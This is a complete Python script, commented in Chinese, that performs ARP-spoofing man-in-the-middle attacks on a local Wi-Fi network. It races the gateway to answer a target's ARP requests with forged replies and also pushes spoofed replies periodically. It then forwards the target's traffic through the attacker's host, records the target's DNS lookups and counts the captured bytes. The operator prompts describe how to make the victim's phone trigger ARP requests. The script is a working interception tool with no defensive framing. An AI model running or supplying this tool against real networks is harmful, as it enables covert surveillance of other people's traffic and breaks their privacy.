#!/usr/bin/env python3
"""
ARP 抢答模式 (ARP Race / On-demand Spoofing)

原理：监听目标的 ARP 请求，抢在真网关前回复
用法（管理员）: python arp_race.py <目标IP> [秒数]
"""
import sys
import threading
import time

from scapy.all import ARP, Ether, IP, DNS, srp, sendp, sniff
from scapy.arch.windows import get_windows_if_list


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            v4 = [x for x in i.get("ips", []) if ":" not in x and not x.startswith("169.254")]
            if v4:
                return f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""), v4[0]
    return None, None, None, None


def gateway(alias="WLAN"):
    import re
    import subprocess
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').'
               'IPv4DefaultGateway.NextHop"' % alias)
        o = subprocess.check_output(cmd, shell=True, timeout=15)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                t = o.decode(enc)
                break
            except Exception:
                continue
        else:
            t = ""
        for ln in t.splitlines():
            ln = ln.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", ln):
                return ln
    except Exception:
        pass
    return None


def resolve(npf, ip, tries=3):
    for _ in range(tries):
        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                      iface=npf, timeout=2, verbose=0)
        for _s, r in ans:
            return r.hwsrc
        time.sleep(0.3)
    return None


def main():
    TARGET = sys.argv[1] if len(sys.argv) > 1 else None
    DUR = int(sys.argv[2]) if len(sys.argv) > 2 else 60
    if not TARGET:
        print("用法: python arp_race.py <目标IP> [秒数]")
        return

    npf, desc, mymac, myip = pick_wlan()
    gw = gateway()
    print("=" * 64)
    print(f"  ARP 抢答模式")
    print(f"  网卡   {desc}")
    print(f"  本机   {myip}  {mymac}")
    print(f"  网关   {gw}")
    print(f"  目标   {TARGET}")
    print("=" * 64)

    tmac = resolve(npf, TARGET)
    if not tmac:
        print("[X] 目标无 ARP 响应")
        return
    gmac = resolve(npf, gw)
    if not gmac:
        print("[X] 网关无响应")
        return
    print(f"  目标MAC  {tmac}")
    print(f"  网关MAC  {gmac}")
    print()

    stats = {"race": 0, "push": 0, "rx": 0, "fwd": 0, "dns": [], "bytes": 0, "errors": 0}
    running = {"v": True}
    lock = threading.Lock()

    def handle(pkt):
        if not running["v"]:
            return
        try:
            # ========== ARP 抢答 ==========
            if ARP in pkt:
                a = pkt[ARP]
                if a.op == 1:   # ARP request
                    esrc = (pkt[Ether].src or "").lower() if Ether in pkt else ""
                    # 手机问网关 → 抢答
                    if a.pdst == gw and esrc == tmac.lower():
                        r1 = (Ether(src=mymac, dst=tmac) /
                              ARP(op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac))
                        sendp(r1, iface=npf, verbose=0)
                        sendp(r1, iface=npf, verbose=0)   # 发两次提高命中
                        with lock:
                            stats["race"] += 1
                    # 网关问手机 → 抢答
                    elif a.pdst == TARGET and esrc == gmac.lower():
                        r2 = (Ether(src=mymac, dst=gmac) /
                              ARP(op=2, psrc=TARGET, hwsrc=mymac, pdst=gw, hwdst=gmac))
                        sendp(r2, iface=npf, verbose=0)
                        sendp(r2, iface=npf, verbose=0)
                        with lock:
                            stats["race"] += 1
                return

            # ========== 数据包处理 ==========
            if IP not in pkt:
                return
            if (pkt[Ether].dst or "").lower() != mymac.lower():
                return

            sz = len(pkt)
            with lock:
                stats["rx"] += 1
                stats["bytes"] += sz

            # DNS 记录
            if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                try:
                    q = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                    with lock:
                        stats["dns"].append(q)
                except Exception:
                    pass

            # 转发
            if pkt[IP].src == TARGET:
                sendp(Ether(src=mymac, dst=gmac) / pkt[IP], iface=npf, verbose=0)
            elif pkt[IP].dst == TARGET:
                sendp(Ether(src=mymac, dst=tmac) / pkt[IP], iface=npf, verbose=0)
            else:
                return
            with lock:
                stats["fwd"] += 1
        except Exception as e:
            with lock:
                stats["errors"] += 1

    def pusher():
        """辅助：定期推送（不是主力，但能加速 ARP 表更新）"""
        while running["v"]:
            try:
                p1 = Ether(src=mymac, dst=tmac) / ARP(
                    op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac)
                p2 = Ether(src=mymac, dst=gmac) / ARP(
                    op=2, psrc=TARGET, hwsrc=mymac, pdst=gw, hwdst=gmac)
                sendp([p1, p2], iface=npf, verbose=0)
                with lock:
                    stats["push"] += 2
            except Exception:
                pass
            time.sleep(3.0)   # 比之前 1.5 秒更慢，减少干扰

    threading.Thread(target=pusher, daemon=True).start()

    print(f"[+] 开始抢答，持续 {DUR} 秒")
    print("    >>> 现在做：手机打开浏览器访问 http://neverssl.com <<<")
    print("    >>> 手机 WiFi 关掉再开会更快触发 ARP 请求 <<<")
    print()

    def sniffer():
        try:
            sniff(iface=npf, prn=handle, store=False,
                  filter=f"arp or host {TARGET}", timeout=DUR + 5)
        except Exception as e:
            print("[sniff err]", e)

    threading.Thread(target=sniffer, daemon=True).start()

    for i in range(DUR):
        time.sleep(1)
        with lock:
            print(f"  [{i+1:02d}s] 抢答={stats['race']:<3} 推送={stats['push']:<3} "
                  f"捕获={stats['rx']:<4} 转发={stats['fwd']:<4} DNS={len(stats['dns'])}")

    running["v"] = False
    time.sleep(1)

    print()
    print("=" * 64)
    with lock:
        print(f"  抢答次数   {stats['race']}")
        print(f"  推送次数   {stats['push']}")
        print(f"  捕获包     {stats['rx']}")
        print(f"  转发包     {stats['fwd']}")
        print(f"  流量       {stats['bytes']/1024:.1f} KB")
        print(f"  DNS 记录   {len(stats['dns'])}")
        if stats["dns"]:
            print("  DNS 明细（前 30）:")
            for q in stats["dns"][:30]:
                print(f"    {q}")
    print("=" * 64)

    print("\n[恢复 ARP 表]")
    r1 = Ether(src=gmac, dst=tmac) / ARP(op=2, psrc=gw, hwsrc=gmac, pdst=TARGET, hwdst=tmac)
    r2 = Ether(src=tmac, dst=gmac) / ARP(op=2, psrc=TARGET, hwsrc=tmac, pdst=gw, hwdst=gmac)
    for _ in range(5):
        sendp([r1, r2], iface=npf, verbose=0)
        time.sleep(0.25)
    print("[OK] 已恢复")


if __name__ == "__main__":
    main()
